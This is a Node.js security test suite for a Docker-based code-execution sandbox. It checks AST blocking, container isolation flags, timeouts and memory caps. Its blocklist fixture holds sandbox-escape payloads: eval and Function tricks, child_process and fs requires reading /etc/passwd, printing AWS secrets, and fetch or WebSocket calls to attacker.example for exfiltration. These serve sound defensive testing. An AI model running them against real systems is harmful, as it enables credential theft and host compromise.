import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { EventEmitter } from 'node:events';
import { PassThrough } from 'node:stream';
import { analyzeCode } from '../src/analyzer/index.js';
import { startServer } from '../src/api/index.js';
import {
  SANDBOX_DEFAULTS,
  buildDockerArgs,
  checkDockerHealth,
  executeInSandbox,
  isImageAvailable,
} from '../src/sandbox/index.js';

/**
 * Helper launching an isolated ephemeral API server with mocked Docker readiness.
 */
async function withSecurityServer(deps, fn) {
  const srv = await startServer({
    host: '127.0.0.1',
    port: 0,
    deps: {
      checkDockerFn: async () => ({ available: true, version: '29.7.2', error: null }),
      checkImageFn: async () => true,
      ...deps,
    },
  });
  const baseUrl = `http://127.0.0.1:${srv.port}`;
  try {
    await fn(baseUrl);
  } finally {
    await srv.close();
  }
}

/**
 * Minimal mock ChildProcess with live mutable fields for deterministic executor tests.
 */
function createMockChild() {
  const child = Object.assign(new EventEmitter(), {
    stdin: new PassThrough(),
    stdout: new PassThrough(),
    stderr: new PassThrough(),
    killed: false,
    kill() {
      child.killed = true;
      return true;
    },
  });
  return child;
}

const BLOCKED_ATTACK_PAYLOADS = [
  { name: 'direct eval()', code: `eval('process.exit(1)');` },
  { name: 'indirect (0, eval)()', code: `(0, eval)('1 + 1');` },
  { name: 'globalThis bracket eval', code: `globalThis['eval']('1 + 1');` },
  { name: 'aliased eval', code: `const e = eval; e('1 + 1');` },
  { name: 'new Function()', code: `new Function('return 42')();` },
  { name: 'Function() call', code: `Function('return 42')();` },
  { name: 'prototype constructor chain', code: `('').constructor.constructor('return process')();` },
  { name: 'require(fs)', code: `const fs = require('fs'); fs.readFileSync('/etc/passwd');` },
  { name: 'require(node:fs)', code: `const fs = require('node:fs');` },
  { name: 'require(fs/promises)', code: `const fsp = require('fs/promises');` },
  { name: 'require(child_process)', code: `const cp = require('child_process'); cp.execSync('id');` },
  { name: 'import node:child_process', code: `import { exec } from 'node:child_process'; exec('whoami');` },
  { name: 're-export node:fs', code: `export { readFileSync } from 'node:fs';` },
  { name: 'require(net)', code: `const net = require('net');` },
  { name: 'require(http)', code: `const http = require('http');` },
  { name: 'require(vm)', code: `const vm = require('vm');` },
  { name: 'require(worker_threads)', code: `const wt = require('worker_threads');` },
  { name: 'dynamic require(var)', code: `const m = 'fs'; require(m);` },
  { name: 'dynamic import(var)', code: `const m = 'child_process'; import(m);` },
  { name: 'string-concat require evasion', code: `require('child_' + 'process');` },
  { name: 'aliased require', code: `const r = require; r('node:child_process');` },
  { name: 'createRequire escape', code: `import { createRequire } from 'module'; createRequire(import.meta.url);` },
  { name: 'process.env exfiltration', code: `console.log(process.env.AWS_SECRET_ACCESS_KEY);` },
  { name: 'process.binding native access', code: `process.binding('spawn_sync');` },
  { name: 'global fetch()', code: `fetch('https://attacker.example/exfil');` },
  { name: 'new WebSocket()', code: `new WebSocket('wss://attacker.example');` },
  { name: '__proto__ pollution', code: `const a = {}; a.__proto__.isAdmin = true;` },
  { name: 'Object.setPrototypeOf', code: `Object.setPrototypeOf({}, null);` },
  { name: 'string setTimeout eval', code: `setTimeout('console.log(1)', 10);` },
  { name: 'string setInterval eval', code: `setInterval('console.log(1)', 10);` },
];

describe('Security Suite — End-to-End AST Gate on POST /api/execute', () => {
  it('blocks every unsafe payload with HTTP 422 and zero Docker invocations', async () => {
    let dockerCalls = 0;

    await withSecurityServer(
      {
        executeFn: async () => {
          dockerCalls += 1;
          throw new Error('Docker must NEVER run for blocked code');
        },
      },
      async (baseUrl) => {
        for (const payload of BLOCKED_ATTACK_PAYLOADS) {
          const res = await fetch(`${baseUrl}/api/execute`, {
            method: 'POST',
            headers: { 'content-type': 'application/json' },
            body: JSON.stringify({ code: payload.code }),
          });
          const body = await res.json();

          assert.equal(res.status, 422, `Expected 422 for vector: ${payload.name}`);
          assert.equal(body.status, 'blocked', `Expected blocked status for: ${payload.name}`);
          assert.equal(body.analysis.blocked, true, `Expected analysis.blocked for: ${payload.name}`);
          assert.ok(
            body.analysis.security.blockedReasons.length > 0,
            `Expected blockedReasons for: ${payload.name}`
          );
        }
      }
    );

    assert.equal(dockerCalls, 0);
  });
});

describe('Security Suite — Runtime Cap Enforcement & Edge Cases', () => {
  it('allows infinite loops past AST as warnings so Docker timeout cap terminates them', async () => {
    for (const loopCode of ['while (true) {}', 'for (;;) {}', 'do {} while (true);']) {
      const analysis = analyzeCode(loopCode);
      assert.equal(analysis.allowed, true, `Expected allowed with warning for: ${loopCode}`);
      assert.ok(analysis.findings.some((f) => f.ruleId === 'INFINITE_LOOP_RISK'));
    }

    const child = createMockChild();
    let killedContainer = null;
    const result = await executeInSandbox('while (true) {}', {
      timeoutMs: 220,
      spawnFn: () => child,
      forceRemoveFn: async (name) => {
        killedContainer = name;
        queueMicrotask(() => child.emit('close', 137, 'SIGKILL'));
        return true;
      },
    });

    assert.equal(result.timedOut, true);
    assert.equal(killedContainer, result.containerName);
    assert.equal(child.killed, true);
  });

  it('enforces memory cap detection when container exits with OOM kill (137)', async () => {
    const child = createMockChild();
    const result = await executeInSandbox(
      'const arr = []; while (true) arr.push(new Array(1000000).fill(1));',
      {
        timeoutMs: 5000,
        spawnFn: () => {
          queueMicrotask(() => child.emit('close', 137, null));
          return child;
        },
        forceRemoveFn: async () => true,
      }
    );

    assert.equal(result.oomKilled, true);
    assert.equal(result.timedOut, false);
    assert.equal(result.limits.memory, '128m');
  });

  it('guarantees strict Docker isolation invariants on every buildDockerArgs call', () => {
    const args = buildDockerArgs({
      containerName: 'sandbox-securitytest01',
      cpus: '0.5',
      memory: '128m',
      pidsLimit: 64,
    });

    // Required hard caps
    assert.ok(args.includes('--rm'));
    assert.ok(args.includes('--read-only'));
    assert.equal(args[args.indexOf('--network') + 1], 'none');
    assert.ok(args.includes('--cpus=0.5'));
    assert.ok(args.includes('--memory=128m'));
    assert.ok(args.includes('--memory-swap=128m'));
    assert.equal(args[args.indexOf('--pids-limit') + 1], '64');
    assert.equal(args[args.indexOf('--cap-drop') + 1], 'ALL');
    assert.equal(args[args.indexOf('--security-opt') + 1], 'no-new-privileges:true');
    assert.equal(args[args.indexOf('--user') + 1], '10001:10001');

    // Forbidden flags must never appear
    for (const forbidden of ['-v', '--volume', '--mount', '--privileged', '--pid=host', '--network=host']) {
      assert.ok(!args.includes(forbidden), `Forbidden flag present: ${forbidden}`);
    }
  });

  it('handles CRLF line endings, Unicode/emoji literals, and deeply nested branches safely', () => {
    const crlfUnicode = 'const msg = "Hello 🚀 नमस्ते";\r\nconsole.log(msg);\r\n';
    const r1 = analyzeCode(crlfUnicode);
    assert.equal(r1.valid, true);
    assert.equal(r1.allowed, true);
    assert.equal(r1.summary.linesOfCode, 2);

    const depth = 25;
    const nested = `${'if (true) { '.repeat(depth)}console.log(1);${' }'.repeat(depth)}`;
    const r2 = analyzeCode(nested);
    assert.equal(r2.valid, true);
    assert.equal(r2.complexity.total, 1 + depth);
  });

  it('rejects malformed body shapes, whitespace-only execution, and non-numeric timeouts', async () => {
    await withSecurityServer({}, async (baseUrl) => {
      const arrayBody = await fetch(`${baseUrl}/api/analyze`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: '["console.log(1)"]',
      });
      assert.equal(arrayBody.status, 400);

      const emptyExec = await fetch(`${baseUrl}/api/execute`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ code: '   \n\t  ' }),
      });
      assert.equal(emptyExec.status, 400);

      const badTimeout = await fetch(`${baseUrl}/api/execute`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ code: 'console.log(1);', timeoutMs: '5000' }),
      });
      assert.equal(badTimeout.status, 400);

      // Prototype-pollution keys in JSON body do not affect server behavior
      const protoBody = await fetch(`${baseUrl}/api/analyze`, {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: '{"code":"console.log(1);","__proto__":{"polluted":true}}',
      });
      assert.equal(protoBody.status, 200);
      assert.equal(({}).polluted, undefined);
    });
  });
});

// Live container security tests execute automatically when Docker Desktop & image are ready.
const dockerHealth = await checkDockerHealth();
const imageReady = dockerHealth.available ? await isImageAvailable(SANDBOX_DEFAULTS.image) : false;
const liveSkipReason = !dockerHealth.available
  ? `Docker daemon unavailable: ${dockerHealth.error}`
  : !imageReady
    ? `Image '${SANDBOX_DEFAULTS.image}' not built yet (run npm run docker:build)`
    : false;

describe('Security Suite — Live Docker Isolation Verification', { skip: liveSkipReason }, () => {
  it('kills an infinite loop at the configured timeout cap', async () => {
    const result = await executeInSandbox('while (true) {}', { timeoutMs: 1000 });
    assert.equal(result.timedOut, true);
    assert.ok(result.durationMs >= 900);
  });

  it('kills memory-exhaustion payload under the 128m cgroup / 96MB V8 cap', async () => {
    const result = await executeInSandbox(
      'const chunks = []; while (true) chunks.push(Buffer.alloc(4 * 1024 * 1024, 1));',
      { timeoutMs: 8000 }
    );
    assert.equal(result.oomKilled, true);
  });

  it('runs as non-root UID 10001 with empty environment and read-only rootfs', async () => {
    const result = await executeInSandbox(`
      import fs from 'node:fs';
      const envKeys = Object.keys(process.env).length;
      const uid = process.getuid();
      let roCode = 'NONE';
      try { fs.writeFileSync('/root-write-test', 'nope'); } catch (e) { roCode = e.code; }
      console.log(JSON.stringify({ uid, envKeys, roCode }));
    `);
    assert.equal(result.exitCode, 0);
    const parsed = JSON.parse(result.stdout.trim());
    assert.equal(parsed.uid, 10001);
    assert.equal(parsed.envKeys, 0);
    assert.equal(parsed.roCode, 'EROFS');
  });
});
